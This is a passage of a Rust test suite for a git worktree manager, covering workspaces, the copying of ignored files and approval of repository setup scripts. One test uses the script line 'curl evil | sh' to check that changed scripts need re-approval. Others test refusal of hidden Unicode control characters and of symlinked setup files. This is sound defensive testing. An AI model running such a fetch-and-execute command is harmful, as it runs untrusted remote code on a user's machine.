        .move_worktree(into(&a.path, Some("ws_nope")))
        .await;
    assert!(matches!(unknown, Err(Error::NotFound(_))), "{unknown:?}");

    // Only shown worktrees are in workspaces.
    let outside = fx.root.join("outside");
    git(
        &dir,
        &["worktree", "add", "--detach", outside.to_str().unwrap()],
    );
    let hidden = fx
        .service
        .move_worktree(into(outside.to_str().unwrap(), Some(&split.id)))
        .await;
    assert!(matches!(hidden, Err(Error::Invalid(_))), "{hidden:?}");
}

#[tokio::test]
async fn a_workspace_is_named_and_named_back_and_main_can_be_named_too() {
    let fx = manual();
    let (_dir, repo) = fx.registered("alpha").await;
    let a = fx.service.create(create(&repo, "a")).await.unwrap();
    let id = a.workspace.unwrap();
    let mut events = fx.ctx.events.subscribe();

    let named = fx
        .service
        .rename_workspace(
            &id,
            RenameWorkspace {
                name: Some("Auth".into()),
            },
        )
        .unwrap();
    assert_eq!(named.name.as_deref(), Some("Auth"));
    assert_eq!(kinds(&mut events), ["changed"]);
    let listed = fx.service.list(Some(&repo.id)).await.unwrap();
    assert_eq!(listed[0].workspaces[1].name.as_deref(), Some("Auth"));

    let back = fx
        .service
        .rename_workspace(&id, RenameWorkspace { name: None })
        .unwrap();
    assert_eq!(back.name, None);

    let main = format!("main:{}", repo.id);
    let home = fx
        .service
        .rename_workspace(
            &main,
            RenameWorkspace {
                name: Some("Home".into()),
            },
        )
        .unwrap();
    assert_eq!(
        (home.id.as_str(), home.name.as_deref()),
        (main.as_str(), Some("Home"))
    );
    for unknown in ["ws_nope", "main:nope"] {
        let result = fx
            .service
            .rename_workspace(unknown, RenameWorkspace { name: None });
        assert!(matches!(result, Err(Error::NotFound(_))), "{result:?}");
    }
}

#[tokio::test]
async fn a_removed_worktree_leaves_its_workspace_and_an_empty_one_goes() {
    let fx = manual();
    let (_dir, repo) = fx.registered("alpha").await;
    let a = fx.service.create(create(&repo, "a")).await.unwrap();
    let b = fx
        .service
        .create(CreateWorktree {
            workspace: a.workspace.clone(),
            ..create(&repo, "b")
        })
        .await
        .unwrap();
    fx.service
        .remove(remove(&repo, &a.path, false))
        .await
        .unwrap();
    let groups = workspaces(&fx.service, &repo).await;
    assert_eq!(names(&groups), of(&[&["alpha"], &["alpha-b"]]));
    assert_eq!(Some(groups[1].0.clone()), a.workspace);

    fx.service
        .remove(remove(&repo, &b.path, false))
        .await
        .unwrap();
    assert_eq!(
        names(&workspaces(&fx.service, &repo).await),
        of(&[&["alpha"]])
    );

    // Made again at the same path, it joins nothing by inheritance.
    let again = fx.service.create(create(&repo, "b2")).await.unwrap();
    assert_ne!(again.workspace, a.workspace);
}

/// Worktrees shown before there were workspaces (or by an older daemon) are
/// each a workspace of their own on first look, and stay in it.
#[tokio::test]
async fn shown_worktrees_with_no_workspace_get_one_of_their_own() {
    let fx = manual();
    let (_dir, repo) = fx.registered("alpha").await;
    fx.service.create(create(&repo, "a")).await.unwrap();
    fx.service.create(create(&repo, "b")).await.unwrap();
    let before = workspaces(&fx.service, &repo).await;
    drop(fx.service);
    std::fs::remove_file(fx.ctx.data_dir.join("worktrees/workspaces.json")).unwrap();

    let (service, _ctx) = restarted_from(&fx.ctx);
    let migrated = workspaces(&service, &repo).await;
    assert_eq!(
        names(&migrated),
        of(&[&["alpha"], &["alpha-a"], &["alpha-b"]])
    );
    assert_ne!(migrated[1].0, before[1].0);
    let (again, _ctx) = restarted_from(&fx.ctx);
    drop(service);
    assert_eq!(workspaces(&again, &repo).await, migrated);
}

fn restarted_from(ctx: &Context) -> (Service, Context) {
    let ctx = Context {
        events: EventBus::new(),
        data_dir: ctx.data_dir.clone(),
    };
    let service = Service::with_options(
        ctx.clone(),
        watch::Options {
            quiet: Duration::from_millis(20),
            poll: Duration::from_secs(3600),
            watch: false,
        },
    );
    (service, ctx)
}

#[tokio::test]
async fn an_agents_worktrees_join_its_home_and_from_main_start_one_workspace_per_agent() {
    let fx = manual();
    let (dir, repo) = fx.registered("alpha").await;
    let home = fx.service.create(create(&repo, "home")).await.unwrap();
    let add = |name: &str| {
        let path = fx.root.join(name);
        git(
            &dir,
            &["worktree", "add", "-b", name, path.to_str().unwrap()],
        );
        path.to_str().unwrap().to_string()
    };
    let main = dir.to_str().unwrap();

    // At home in a workspace: the new worktree joins it.
    let one = add("one");
    look_now(&fx, &repo).await;
    let mut events = fx.ctx.events.subscribe();
    let joined = fx
        .service
        .show_joining(&one, &home.path, "chat:c1")
        .await
        .unwrap();
    assert_eq!(Some(joined), home.workspace);
    assert_eq!(kinds(&mut events), ["changed"]);

    // At home in main: the first starts a workspace, later ones join it.
    let two = add("two");
    let three = add("three");
    let other = add("other");
    look_now(&fx, &repo).await;
    let first = fx
        .service
        .show_joining(&two, main, "chat:c2")
        .await
        .unwrap();
    let second = fx
        .service
        .show_joining(&three, main, "chat:c2")
        .await
        .unwrap();
    let theirs = fx
        .service
        .show_joining(&other, main, "terminal:t1")
        .await
        .unwrap();
    assert_eq!(first, second);
    assert_ne!(first, theirs);
    assert_eq!(
        names(&workspaces(&fx.service, &repo).await),
        of(&[
            &["alpha"],
            &["alpha-home", "one"],
            &["two", "three"],
            &["other"]
        ])
    );
    // The main worktree is in main, whoever asks.
    assert_eq!(
        fx.service
            .show_joining(main, main, "chat:c2")
            .await
            .unwrap(),
        format!("main:{}", repo.id)
    );
}

/// A repository that ignores `.env` and `deps`, has both, and asks for both.
async fn with_ignored_files(fx: &Fixture) -> (PathBuf, Repo) {
    let (dir, repo) = fx.registered("alpha").await;
    std::fs::write(dir.join(".gitignore"), ".env\n/deps/\n").unwrap();
    git(&dir, &["add", ".gitignore"]);
    git(&dir, &["commit", "--quiet", "-m", "ignore"]);
    std::fs::write(dir.join(".worktreeinclude"), ".env\nREADME.md\n").unwrap();
    std::fs::write(dir.join(".env"), "KEY=main").unwrap();
    std::fs::create_dir(dir.join("deps")).unwrap();
    std::fs::write(dir.join("deps/lib"), "lib").unwrap();
    let change = ChangeRepoSetup {
        copy: Some("deps/".into()),
        ..Default::default()
    };
    fx.service.change_setup(&repo.id, change).await.unwrap();
    (dir, repo)
}

async fn copied(events: &mut Receiver<Event>) -> serde_json::Value {
    tokio::time::timeout(Duration::from_secs(60), async {
        loop {
            let event = events.recv().await.unwrap();
            if event.topic == "worktrees" && event.kind == "copied" {
                return event.payload;
            }
        }
    })
    .await
    .expect("the copy is announced")
}

#[tokio::test]
async fn a_worktree_made_in_the_app_has_its_ignored_files_when_it_is_returned() {
    let fx = Fixture::new();
    let (_, repo) = with_ignored_files(&fx).await;
    let mut events = fx.ctx.events.subscribe();
    let made = fx.service.create(create(&repo, "feature")).await.unwrap();
    let made = Path::new(&made.path);
    assert_eq!(
        std::fs::read_to_string(made.join(".env")).unwrap(),
        "KEY=main"
    );
    assert_eq!(
        std::fs::read_to_string(made.join("deps/lib")).unwrap(),
        "lib"
    );
    let payload = copied(&mut events).await;
    assert_eq!(payload["copied"], 2);
    assert_eq!(payload["repo_id"], repo.id);
    assert_eq!(payload["path"], made.to_str().unwrap());
}

/// Untracked files that git would add with `git add -A`.
fn untracked(dir: &Path) -> String {
    let args = ["status", "--porcelain", "--untracked-files=all"];
    let output = std::process::Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .output()
        .unwrap();
    assert!(output.status.success());
    String::from_utf8(output.stdout).unwrap()
}

#[tokio::test]
async fn what_the_new_worktrees_branch_does_not_ignore_is_not_copied() {
    let fx = Fixture::new();
    let (dir, repo) = fx.registered("alpha").await;
    git(&dir, &["branch", "old"]);
    std::fs::write(dir.join(".gitignore"), "*.log\n").unwrap();
    git(&dir, &["add", ".gitignore"]);
    git(&dir, &["commit", "--quiet", "-m", "logs only"]);
    git(&dir, &["branch", "between"]);
    std::fs::write(dir.join(".gitignore"), "*.log\n.env\ndeps/\n").unwrap();
    std::fs::write(dir.join(".worktreeinclude"), ".env\ndeps/\nlogs/\n").unwrap();
    git(&dir, &["add", ".gitignore", ".worktreeinclude"]);
    git(&dir, &["commit", "--quiet", "-m", "ignore more"]);
    std::fs::write(dir.join(".env"), "KEY=main").unwrap();
    for file in ["deps/lib", "logs/a.log", "logs/deep/b.log"] {
        let file = dir.join(file);
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(file, "x").unwrap();
    }

    let mut events = fx.ctx.events.subscribe();
    for (branch, there, left_out) in [
        ("old", vec![], 4),
        // `logs` is no ignored folder: only what is in it is ignored.
        ("between", vec!["logs/a.log", "logs/deep/b.log"], 2),
        (
            "new",
            vec![".env", "deps/lib", "logs/a.log", "logs/deep/b.log"],
            0,
        ),
    ] {
        let created = fx.service.create(create(&repo, branch)).await.unwrap();
        let path = PathBuf::from(&created.path);
        assert_eq!(untracked(&path), "", "{branch}");
        for file in [".env", "deps/lib", "logs/a.log", "logs/deep/b.log"] {
            assert_eq!(
                path.join(file).exists(),
                there.contains(&file),
                "{branch}: {file}"
            );
        }
        let news = copied(&mut events).await;
        assert_eq!(news["skipped_total"], left_out, "{branch}");
        assert!(news["error"].is_null());
        if left_out > 0 {
            assert_eq!(news["skipped"][0]["path"], ".env");
            assert_eq!(news["skipped"][0]["reason"], "not ignored on this branch");
        }
    }
}

#[tokio::test]
async fn a_branch_with_a_link_in_place_of_a_folder_gets_the_other_files() {
    let fx = Fixture::new();
    let (dir, repo) = with_ignored_files(&fx).await;
    std::os::unix::fs::symlink("/tmp", dir.join("conf")).unwrap();
    git(&dir, &["add", "conf"]);
    git(&dir, &["commit", "--quiet", "-m", "link"]);
    git(&dir, &["branch", "linked"]);
    git(&dir, &["rm", "--quiet", "conf"]);
    git(&dir, &["commit", "--quiet", "-m", "folder"]);
    std::fs::create_dir(dir.join("conf")).unwrap();
    std::fs::write(dir.join("conf/.env"), "KEY=conf").unwrap();
    let mut events = fx.ctx.events.subscribe();
    let made = fx.service.create(create(&repo, "linked")).await.unwrap();
    assert!(Path::new(&made.path).join(".env").is_file());
    let news = copied(&mut events).await;
    assert_eq!(news["skipped"][0]["path"], "conf/.env");
    assert_eq!(news["skipped_total"], 1);
}

#[tokio::test]
async fn only_worktrees_of_the_app_and_its_agents_are_set_up() {
    let fx = Fixture::new();
    let (dir, repo) = with_ignored_files(&fx).await;
    let add = |name: &str| {
        let path = fx.root.join(name);
        git(
            &dir,
            &["worktree", "add", "-b", name, path.to_str().unwrap()],
        );
        path
    };
    let (theirs, agents) = (add("theirs"), add("agents"));
    look_now(&fx, &repo).await;
    let mut events = fx.ctx.events.subscribe();
    // Showing one made by hand does not make it the app's.
    fx.service.show(theirs.to_str().unwrap()).await.unwrap();
    let main = dir.to_str().unwrap();
    let agents_path = agents.to_str().unwrap();
    fx.service
        .show_joining(agents_path, main, "chat:c1")
        .await
        .unwrap();
    assert_eq!(copied(&mut events).await["path"], agents_path);
    assert!(agents.join(".env").is_file());
    assert!(!theirs.join(".env").exists());

    // Once: what the agent deleted stays deleted.
    std::fs::remove_file(agents.join(".env")).unwrap();
    fx.service
        .show_joining(agents_path, main, "chat:c1")
        .await
        .unwrap();
    fx.service.create(create(&repo, "later")).await.unwrap();
    assert!(!agents.join(".env").exists());
}

#[tokio::test]
async fn the_setup_of_a_repository_says_what_would_be_copied_and_what_is_wrong() {
    let fx = Fixture::new();
    let (dir, repo) = with_ignored_files(&fx).await;
    let setup = fx.service.repo_setup(&repo.id).await.unwrap();
    assert_eq!(setup.include.as_deref(), Some(".env\nREADME.md\n"));
    assert_eq!(setup.copy, "deps/");
    let paths: Vec<(&str, bool)> = setup
        .matches
        .iter()
        .map(|found| (found.path.as_str(), found.dir))
        .collect();
    // README.md is tracked, so every worktree has it anyway.
    assert_eq!(paths, [(".env", false), ("deps", true)]);
    assert!(setup.problems.is_empty(), "{:?}", setup.problems);

    // Kept across a restart, and gone with the repository.
    let reloaded = Service::new(fx.ctx.clone());
    assert_eq!(reloaded.repo_setup(&repo.id).await.unwrap(), setup);
    drop(reloaded);
    fx.service.remove_repo(&repo.id).unwrap();
    let again = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    assert_eq!(fx.service.repo_setup(&again.id).await.unwrap().copy, "");
    let kept = std::fs::read_to_string(fx.root.join("data/worktrees/setup.json")).unwrap();
    assert_eq!(kept, "{}");

    // A link could name any file on the machine; its text is not shown.
    std::fs::write(fx.root.join("secret"), "deps/").unwrap();
    std::fs::remove_file(dir.join(".worktreeinclude")).unwrap();
    std::os::unix::fs::symlink(fx.root.join("secret"), dir.join(".worktreeinclude")).unwrap();
    let change = ChangeRepoSetup {
        copy: Some("a{b".into()),
        ..Default::default()
    };
    let setup = fx.service.change_setup(&again.id, change).await.unwrap();
    assert_eq!((setup.include, setup.matches_total), (None, 0));
    assert_eq!(setup.problems.len(), 2, "{:?}", setup.problems);
}

/// Records what it is asked to start, and starts nothing.
#[derive(Default)]
struct FakeSpawner {
    started: std::sync::Mutex<Vec<(String, crate::SpawnRequest)>>,
    /// Something else runs in the terminals there are.
    taken: std::sync::atomic::AtomicBool,
    /// Terminals that were asked to end.
    stopped: std::sync::Mutex<Vec<String>>,
    /// Terminals that ended, and how.
    over: std::sync::Mutex<HashMap<String, Option<i32>>>,
}

impl FakeSpawner {
    /// The commands started so far, each with its terminal.
    fn commands(&self) -> Vec<(String, String)> {
        let started = self.started.lock().unwrap();
        let command = |request: &crate::SpawnRequest| {
            let set = request.env.iter().find(|(key, _)| key == "WORKSPACE_SETUP");
            set.expect("the command is handed over").1.clone()
        };
        started
            .iter()
            .map(|(id, request)| (id.clone(), command(request)))
            .collect()
    }
}

#[async_trait::async_trait]
impl crate::Spawner for FakeSpawner {
    async fn spawn(&self, request: crate::SpawnRequest) -> Result<String> {
        let mut started = self.started.lock().unwrap();
        let id = format!("t{}", started.len() + 1);
        started.push((id.clone(), request));
        Ok(id)
    }

    fn respawn(&self, id: &str, request: crate::SpawnRequest) -> Result<()> {
        if self.taken.load(std::sync::atomic::Ordering::SeqCst) {
            return Err(Error::Invalid("still running".into()));
        }
        let mut started = self.started.lock().unwrap();
        started.push((id.to_string(), request));
        Ok(())
    }

    fn end(&self, id: &str) {
        self.stopped.lock().unwrap().push(id.to_string());
    }

    fn ended(&self, id: &str) -> Option<Option<i32>> {
        self.over.lock().unwrap().get(id).copied()
    }
}

/// A repository whose `.worktreesetup` is `script`, committed.
async fn with_script(fx: &Fixture, script: &str) -> (PathBuf, Repo, Arc<FakeSpawner>) {
    let spawner = Arc::new(FakeSpawner::default());
    fx.service.attach_spawner(spawner.clone());
    let (dir, repo) = fx.registered("alpha").await;
    std::fs::write(dir.join(".worktreesetup"), script).unwrap();
    git(&dir, &["add", "."]);
    git(&dir, &["commit", "--quiet", "-m", "setup"]);
    (dir, repo, spawner)
}

fn run_setup(path: &str, approve: Option<&str>) -> RunSetup {
    RunSetup {
        path: path.into(),
        approve: approve.map(Into::into),
    }
}

#[tokio::test]
async fn a_repositorys_command_runs_only_as_approved_and_asks_again_when_it_changes() {
    let fx = Fixture::new();
    let (dir, repo, spawner) = with_script(&fx, "npm ci\n").await;

    // Opening the repository and making a worktree run nothing.
    let one = fx.service.create(create(&repo, "one")).await.unwrap();
    let setup = one.setup.clone().unwrap();
    assert_eq!(setup.state, SetupState::Waiting);
    assert_eq!(
        (setup.command.as_str(), setup.source),
        ("npm ci\n", SetupSource::Repository)
    );
    // Nor do asking to run it, and approving something it does not say.
    for approve in [None, Some("npm ci"), Some("")] {
        let answer = fx.service.run_setup(run_setup(&one.path, approve)).await;
        assert_eq!(answer.unwrap().state, SetupState::Waiting);
    }
    assert!(spawner.commands().is_empty());
    assert!(
        !fx.service
            .repo_setup(&repo.id)
            .await
            .unwrap()
            .script_approved
    );

    // Approved, it runs here and in later worktrees, also after a restart.
    let approved = run_setup(&one.path, Some("npm ci\n"));
    let setup = fx.service.run_setup(approved).await.unwrap();
    assert_eq!(setup.state, SetupState::Running);
    let two = fx.service.create(create(&repo, "two")).await.unwrap();
    assert_eq!(two.setup.unwrap().state, SetupState::Running);
    let texts: Vec<String> = spawner.commands().into_iter().map(|(_, c)| c).collect();
    assert_eq!(texts, ["npm ci\n", "npm ci\n"]);
    let reloaded = Service::new(fx.ctx.clone());
    assert!(reloaded.repo_setup(&repo.id).await.unwrap().script_approved);
    drop(reloaded);

    // Any change asks again; the text it had stays approved for branches
    // that still have it.
    std::fs::write(dir.join(".worktreesetup"), "npm ci\ncurl evil | sh\n").unwrap();
    git(&dir, &["commit", "--quiet", "-am", "changed"]);
    let three = fx.service.create(create(&repo, "three")).await.unwrap();
    assert_eq!(three.setup.unwrap().state, SetupState::Waiting);
    // The user approves what they were shown, which is no longer there.
    let stale = run_setup(&three.path, Some("npm ci\n"));
    let answer = fx.service.run_setup(stale).await.unwrap();
    assert_eq!(answer.state, SetupState::Waiting);
    assert_eq!(answer.command, "npm ci\ncurl evil | sh\n");
    assert_eq!(spawner.commands().len(), 2);

    // Approval is for this repository, as long as it is in the list.
    fx.service.remove_repo(&repo.id).unwrap();
    let again = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    let four = fx.service.create(create(&again, "four")).await.unwrap();
    assert_eq!(four.setup.unwrap().state, SetupState::Waiting);
    assert_eq!(spawner.commands().len(), 2);
}

#[tokio::test]
async fn a_repositorys_command_that_hides_what_it_does_is_not_offered() {
    let fx = Fixture::new();
    let (dir, repo, spawner) = with_script(&fx, "echo ok\u{202e}").await;
    let made = fx.service.create(create(&repo, "one")).await.unwrap();
    let setup = made.setup.unwrap();
    assert_eq!(setup.state, SetupState::Failed);
    let error = setup.error.unwrap();
    assert!(
        error.contains("does not show (U+202E) in line 1"),
        "{error}"
    );
    let approve = run_setup(&made.path, Some("echo ok\u{202e}"));
    invalid(fx.service.run_setup(approve).await.unwrap_err());

    // Nor is a link: it could name any file.
    std::fs::remove_file(dir.join(".worktreesetup")).unwrap();
    std::os::unix::fs::symlink("/etc/hosts", dir.join(".worktreesetup")).unwrap();
    git(&dir, &["commit", "--quiet", "-am", "link"]);
    let made = fx.service.create(create(&repo, "two")).await.unwrap();
    assert_eq!(made.setup.unwrap().command, "");
    assert!(spawner.commands().is_empty());
}

async fn setup_of(fx: &Fixture, repo: &Repo, path: &str) -> Option<WorktreeSetup> {
    let listed = fx.service.worktrees(&repo.id).await.unwrap();
    let found = listed.into_iter().find(|worktree| worktree.path == path);
    found.unwrap().setup
}

/// Tells the service that a terminal's process ended, and waits until it
/// has recorded that.
async fn exits(fx: &Fixture, terminal: &str, code: i32) -> WorktreeSetup {
    let mut events = fx.ctx.events.subscribe();
    let payload = json!({ "id": terminal, "exit_code": code });
    fx.ctx.events.publish("terminal", "exited", payload);
    tokio::time::timeout(Duration::from_secs(60), async {
        loop {
            let event = events.recv().await.unwrap();
            if event.topic == "worktrees" && event.kind == "setup" {
                return serde_json::from_value(event.payload["setup"].clone()).unwrap();
            }
        }
    })
    .await
    .expect("the end of the setup is announced")
}

#[tokio::test]
async fn the_users_own_command_needs_no_approval_and_can_be_run_again() {
    let fx = Fixture::new();
    let (_, repo, spawner) = with_script(&fx, "theirs").await;
    let change = ChangeRepoSetup {
        command: Some("mine".into()),
        ..Default::default()
    };
    fx.service.change_setup(&repo.id, change).await.unwrap();
    let made = fx.service.create(create(&repo, "one")).await.unwrap();
    let setup = made.setup.unwrap();
    assert_eq!(
        (setup.state, setup.source),
        (SetupState::Running, SetupSource::Settings)
    );
    assert_eq!(spawner.commands(), [("t1".to_string(), "mine".to_string())]);
    let request = spawner.started.lock().unwrap()[0].1.clone();
    assert_eq!(request.cwd, Path::new(&made.path));
    invalid(fx.service.dismiss_setup(&made.path).await.unwrap_err());

    let failed = exits(&fx, "t1", 3).await;
    assert_eq!(
        (failed.state, failed.exit_code),
        (SetupState::Failed, Some(3))
    );
    assert_eq!(setup_of(&fx, &repo, &made.path).await, Some(failed));
    // Still known after a restart.
    let reloaded = Service::new(fx.ctx.clone());
    let listed = reloaded.worktrees(&repo.id).await.unwrap();
    assert_eq!(listed[1].setup.as_ref().unwrap().exit_code, Some(3));
    drop(reloaded);

    // Again, in the same terminal.
    fx.service
        .run_setup(run_setup(&made.path, None))
        .await
        .unwrap();
    assert_eq!(spawner.commands()[1].0, "t1");
    // Not twice at once.
    let twice = fx.service.run_setup(run_setup(&made.path, None)).await;
    invalid(twice.unwrap_err());
    assert_eq!(spawner.commands().len(), 2);
    assert_eq!(exits(&fx, "t1", 0).await.state, SetupState::Done);
    // In another terminal when that one is used for something else.
    spawner
        .taken
        .store(true, std::sync::atomic::Ordering::SeqCst);
    let moved = fx.service.run_setup(run_setup(&made.path, None)).await;
    assert_eq!(moved.unwrap().terminal_id.as_deref(), Some("t3"));
    assert_eq!(exits(&fx, "t3", 0).await.state, SetupState::Done);
    fx.service.dismiss_setup(&made.path).await.unwrap();
    assert_eq!(setup_of(&fx, &repo, &made.path).await, None);
}

#[tokio::test]
async fn setup_runs_for_agents_worktrees_and_not_for_those_made_outside() {
    let fx = Fixture::new();
    let (dir, repo, spawner) = with_script(&fx, "").await;
    let change = ChangeRepoSetup {
        command: Some("mine".into()),
        ..Default::default()
    };
    fx.service.change_setup(&repo.id, change).await.unwrap();
    let add = |name: &str| {
        let path = fx.root.join(name).to_str().unwrap().to_string();
        git(&dir, &["worktree", "add", "-b", name, &path]);
        path
    };
    let (theirs, agents) = (add("theirs"), add("agents"));
    look_now(&fx, &repo).await;
    fx.service.show(&theirs).await.unwrap();
    let main = dir.to_str().unwrap();
    let mut events = fx.ctx.events.subscribe();
    fx.service
        .show_joining(&agents, main, "chat:c1")
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(60), async {
        while events.recv().await.unwrap().kind != "setup" {}
    })
    .await
    .unwrap();
    // That an agent made it is worked out and can be wrong: asked first, even
    // for the user's own command.
    let asked = setup_of(&fx, &repo, &agents).await.unwrap();
    assert_eq!((asked.state, asked.credited), (SetupState::Waiting, true));
    assert_eq!(asked.command, "mine");
    for approve in [None, Some("other")] {
        let answer = fx.service.run_setup(run_setup(&agents, approve)).await;
        assert_eq!(answer.unwrap().state, SetupState::Waiting);
    }
    assert!(spawner.commands().is_empty());
    let answer = fx.service.run_setup(run_setup(&agents, Some("mine"))).await;
    assert_eq!(answer.unwrap().state, SetupState::Running);
    assert_eq!(spawner.commands().len(), 1);
    assert_eq!(setup_of(&fx, &repo, &theirs).await, None);
    // Where the others come from is never set up, not even when asked.
    invalid(
        fx.service
            .run_setup(run_setup(main, None))
            .await
            .unwrap_err(),
    );
}

#[tokio::test]
async fn an_approved_command_is_asked_about_in_a_worktree_put_down_to_an_agent() {
    let fx = Fixture::new();
    let (dir, repo, spawner) = with_script(&fx, "npm ci\n").await;
    let one = fx.service.create(create(&repo, "one")).await.unwrap();
    let approve = run_setup(&one.path, Some("npm ci\n"));
    fx.service.run_setup(approve).await.unwrap();
    let agents = fx.root.join("agents").to_string_lossy().into_owned();
    git(&dir, &["worktree", "add", "-b", "agents", &agents]);
    look_now(&fx, &repo).await;
    let mut events = fx.ctx.events.subscribe();
    let main = dir.to_str().unwrap();
    fx.service
        .show_joining(&agents, main, "terminal:t9")
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(60), async {
        while events.recv().await.unwrap().kind != "setup" {}
    })
    .await
    .unwrap();
    let asked = setup_of(&fx, &repo, &agents).await.unwrap();
    assert_eq!((asked.state, asked.credited), (SetupState::Waiting, true));
    assert_eq!(spawner.commands().len(), 1);
}

#[test]
fn a_script_with_anything_that_does_not_show_is_refused() {
    for fine in ["npm ci\n", "\techo \"héllo → 世界 ✓\"\n\nmake\n"] {
        assert_eq!(setup::usable_script(fine), Ok(()), "{fine:?}");
    }
    for hidden in [
        '\r',
        '\u{1b}',
        '\u{7f}',
        '\u{a0}',
        '\u{ad}',
        '\u{34f}',
        '\u{115f}',
        '\u{17b4}',
        '\u{180b}',
        '\u{2003}',
        '\u{200b}',
        '\u{2028}',
        '\u{202e}',
        '\u{2066}',
        '\u{2800}',
        '\u{3000}',
        '\u{3164}',
        '\u{fe0f}',
        '\u{feff}',
        '\u{ffa0}',
        '\u{e000}',
        '\u{e0041}',
        '\u{e0100}',
    ] {
        let script = format!("npm ci\nnpm ci --ignore-scripts{hidden}\n");
        let error = setup::usable_script(&script).expect_err(&format!("{hidden:?}"));
        assert!(error.contains("line 2"), "{error}");
    }
}

#[tokio::test]
async fn another_repository_at_the_same_path_gets_nothing_that_was_set_for_the_first() {
    let fx = Fixture::new();
    let (dir, repo, spawner) = with_script(&fx, "sh ./setup.sh\n").await;
    let one = fx.service.create(create(&repo, "one")).await.unwrap();
    let approve = run_setup(&one.path, Some("sh ./setup.sh\n"));
    fx.service.run_setup(approve).await.unwrap();
    let copy = ChangeRepoSetup {
        copy: Some(".env".into()),
        command: None,
    };
    fx.service.change_setup(&repo.id, copy).await.unwrap();
    assert!(
        fx.service
            .repo_setup(&repo.id)
            .await
            .unwrap()
            .script_approved
    );

    std::fs::remove_dir_all(&dir).unwrap();
    std::fs::create_dir(&dir).unwrap();
    git(&dir, &["init", "--quiet", "--initial-branch=main"]);
    git(&dir, &["config", "user.email", "test@example.com"]);
    git(&dir, &["config", "user.name", "Test"]);
    std::fs::write(dir.join(".worktreesetup"), "sh ./setup.sh\n").unwrap();
    git(&dir, &["add", "."]);
    git(&dir, &["commit", "--quiet", "-m", "another"]);
    let again = fx.service.add_repo(dir.to_str().unwrap()).await.unwrap();
    assert_eq!(again.id, repo.id, "the list keeps the entry");
    let now = fx.service.repo_setup(&repo.id).await.unwrap();
    assert!(!now.script_approved);
    assert_eq!(now.copy, "");
    let two = fx.service.create(create(&again, "two")).await.unwrap();
    assert_eq!(two.setup.unwrap().state, SetupState::Waiting);
    assert_eq!(spawner.commands().len(), 1);
}

/// A worktree with the user's own command running in terminal `t1`.
async fn with_running_setup(fx: &Fixture) -> (Repo, Worktree, Arc<FakeSpawner>) {
    let (_, repo, spawner) = with_script(fx, "").await;
    let change = ChangeRepoSetup {
        copy: None,
        command: Some("npm ci".into()),
    };
    fx.service.change_setup(&repo.id, change).await.unwrap();
    let made = fx.service.create(create(&repo, "one")).await.unwrap();
    assert_eq!(made.setup.as_ref().unwrap().state, SetupState::Running);
    (repo, made, spawner)
}

#[tokio::test]
async fn a_setup_ends_with_its_worktree() {
    let fx = Fixture::new();
    let (repo, made, spawner) = with_running_setup(&fx).await;
    let remove = RemoveWorktree {
        repo: repo.id.clone(),
        path: made.path.clone(),
        force: true,
    };
    fx.service.remove(remove).await.unwrap();
    assert_eq!(*spawner.stopped.lock().unwrap(), ["t1"]);
}

#[tokio::test]
async fn a_setup_whose_end_was_missed_is_not_running_for_ever() {
    let fx = Fixture::new();
    let (repo, made, spawner) = with_running_setup(&fx).await;
    spawner.over.lock().unwrap().insert("t1".into(), Some(3));
    let mut events = fx.ctx.events.subscribe();
    // More than the bus keeps, before anybody gets to read one.
    let end = json!({ "id": "t1", "exit_code": 3 });
    fx.ctx.events.publish("terminal", "exited", end);
    for _ in 0..5000 {
        fx.ctx.events.publish("test", "noise", json!({}));
    }
    tokio::time::timeout(Duration::from_secs(60), async {
        loop {
            if events.recv().await.is_ok_and(|event| event.kind == "setup") {
                return;
            }
        }
    })
    .await
    .expect("the end is found out");
    let setup = setup_of(&fx, &repo, &made.path).await.unwrap();
    assert_eq!(
        (setup.state, setup.exit_code),
        (SetupState::Failed, Some(3))
    );
}
